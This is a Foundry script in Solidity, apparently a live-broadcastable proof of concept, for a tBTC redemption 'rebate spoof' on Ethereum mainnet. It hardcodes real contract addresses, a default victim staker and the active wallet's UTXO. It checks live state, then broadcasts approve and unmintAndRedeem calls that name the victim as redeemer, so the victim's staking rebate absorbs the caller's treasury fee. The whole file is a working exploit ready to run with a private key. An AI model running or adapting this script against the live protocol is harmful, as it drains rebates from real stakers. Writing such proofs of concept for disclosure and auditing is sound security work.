// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ITBTCVault {
    function unmintAndRedeem(uint256 amount, bytes calldata redemptionData) external;
}

interface IRebateStaking {
    function getAvailableRebate(address user) external view returns (uint64);
    function getStake(address user) external view returns (uint96);
    function getRebateLength(address user) external view returns (uint256);
}

interface IBridge {
    struct RedemptionRequest {
        address redeemer;
        uint64 requestedAmount;
        uint64 treasuryFee;
        uint64 txMaxFee;
        uint32 requestedAt;
    }
    struct Wallet {
        bytes32 ecdsaWalletID;
        bytes32 mainUtxoHash;
        uint64 pendingRedemptionsValue;
        uint32 createdAt;
        uint32 movingFundsRequestedAt;
        uint32 closingStartedAt;
        uint32 pendingMovedFundsSweepRequestsCount;
        uint8 state;
        bytes32 movingFundsTargetWalletsCommitmentHash;
    }
    function activeWalletPubKeyHash() external view returns (bytes20);
    function redemptionParameters() external view returns (uint64,uint64,uint64,uint64,uint32,uint96,uint32);
    function wallets(bytes20) external view returns (Wallet memory);
    function pendingRedemptions(uint256) external view returns (RedemptionRequest memory);
}

/// @notice Live-broadcastable script for EX-01 tBTC callback-redemption rebate spoof.
/// @dev Reads PRIVATE_KEY / RPC_URL (or FORK_URL for local proof) from env; never stores keys.
///      Run without --broadcast for a dry-run simulation against an RPC/fork where the sender
///      already holds the required tBTC.
contract BroadcastRedeem is Script {
    // Ethereum mainnet (chain id 1) live addresses verified at block 26682323.
    address constant TBTC = 0x18084fbA666a33d37592fA2633fD49a74DD93a88;
    address constant VAULT = 0x9C070027cdC9dc8F82416B2e5314E11DFb4FE3CD;
    address constant BRIDGE = 0x5e4861a80B55f035D899f66772117F00FA0E8e7B;
    address constant REBATE = 0x0184739C32edc3471D3e4860c8E39a5f3Ff85A45;
    address constant VICTIM_DEFAULT = 0x161537090510614dB39D451c84916E7A111464bc;

    // Active tBTC wallet #2 (pubkey HASH160 = 0x08e48c9d...) and its live main UTXO at block 26682323.
    // Display tx 0x233cd513b3c23d6bd47ef6691639e834d5b1afa2adb822e736e09da23f7731e3 reversed to internal order.
    bytes20 constant WALLET_PKH = bytes20(0x08E48c9d5929486D945594Fe9a8FA465ab608F1d);
    bytes32 constant MAIN_UTXO_TX = 0xe331773fa29de036e722b8ada2afb1d534e8391669f67ed46b3dc2b313d53c23;
    uint32 constant MAIN_UTXO_IDX = 0;
    uint64 constant MAIN_UTXO_VAL = 202091080425;
    uint64 constant DUST_THRESHOLD_SAT = 900000;
    uint64 constant FEE_DIVISOR = 500; // 0.2% treasury fee

    function _redemptionData(address redeemer, bytes memory script)
        internal
        pure
        returns (bytes memory)
    {
        return abi.encode(redeemer, WALLET_PKH, MAIN_UTXO_TX, MAIN_UTXO_IDX, MAIN_UTXO_VAL, script);
    }

    function _redemptionKey(bytes memory script) internal pure returns (uint256) {
        return uint256(keccak256(abi.encodePacked(keccak256(script), WALLET_PKH)));
    }

    function run() external {
        require(block.chainid == 1, "WRONG CHAIN: expected Ethereum mainnet chain id 1");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);

        uint64 amountSat = uint64(vm.envOr("REDEEM_SATS", uint256(1_240_000_000)));
        address victim = vm.envOr("VICTIM_STAKER", VICTIM_DEFAULT);
        bytes memory outScript = vm.envBytes("REDEEMER_OUTPUT_SCRIPT");
        require(outScript.length >= 22 && outScript.length <= 34, "REDEEMER_OUTPUT_SCRIPT invalid length");
        require(amountSat >= DUST_THRESHOLD_SAT, "amount below redemption dust threshold");
        uint256 amountTbtc = uint256(amountSat) * 1e10;
        uint64 expectedFee = amountSat / FEE_DIVISOR;

        // ---- Preflight checks (abort before any signature/broadcast) ----
        (uint64 dust, uint64 divisor, uint64 txMaxFee, uint64 txMaxTotalFee, uint32 timeout,,) =
            IBridge(BRIDGE).redemptionParameters();
        require(divisor == FEE_DIVISOR, "fee divisor changed; re-derive economics");
        require(amountSat >= dust, "below live dust threshold");
        require(txMaxFee > 0 && txMaxTotalFee >= txMaxFee, "unexpected tx fee params");

        uint64 available = IRebateStaking(REBATE).getAvailableRebate(victim);
        require(available >= expectedFee, "victim/staker available rebate < fee; choose staker or smaller size");
        require(IRebateStaking(REBATE).getStake(victim) > 0, "staker has zero stake");

        bytes32 computedMainUtxoHash = keccak256(abi.encodePacked(MAIN_UTXO_TX, MAIN_UTXO_IDX, MAIN_UTXO_VAL));
        IBridge.Wallet memory w = IBridge(BRIDGE).wallets(WALLET_PKH);
        require(IBridge(BRIDGE).activeWalletPubKeyHash() == WALLET_PKH, "wallet is no longer active; refresh constants");
        require(w.mainUtxoHash == computedMainUtxoHash, "STALE main UTXO: refresh MAIN_UTXO_* from threshold API");
        require(w.state == 1, "wallet not Live");
        require(
            uint256(w.pendingRedemptionsValue) + uint256(amountSat) - uint256(expectedFee) <= uint256(MAIN_UTXO_VAL),
            "insufficient wallet funds for this redemption"
        );
        require(
            IBridge(BRIDGE).pendingRedemptions(_redemptionKey(outScript)).requestedAt == 0,
            "pending redemption already exists for this output script; use a fresh script"
        );
        require(IERC20(TBTC).balanceOf(attacker) >= amountTbtc, "sender lacks tBTC for REDEEM_SATS");

        console2.log("chain_id:", block.chainid);
        console2.log("sender:", attacker);
        console2.log("victim_staker:", victim);
        console2.log("redeem_amount_sat:", amountSat);
        console2.log("expected_treasury_fee_saved_sat:", expectedFee);
        console2.log("victim_available_rebate_before_sat:", available);
        console2.log("redemption_timeout_seconds:", timeout);

        // ---- Broadcast the two calls ----
        vm.startBroadcast(pk);
        IERC20(TBTC).approve(VAULT, amountTbtc);
        ITBTCVault(VAULT).unmintAndRedeem(amountTbtc, _redemptionData(victim, outScript));
        vm.stopBroadcast();

        // Post-call checks apply in local simulation; for real broadcast, submit.sh re-reads live state.
        IBridge.RedemptionRequest memory req = IBridge(BRIDGE).pendingRedemptions(_redemptionKey(outScript));
        console2.log("post_treasuryFee_sat:", req.treasuryFee);
        console2.log("post_requestedAmount_sat:", req.requestedAmount);
        console2.log("post_redeemer:", req.redeemer);
    }
}
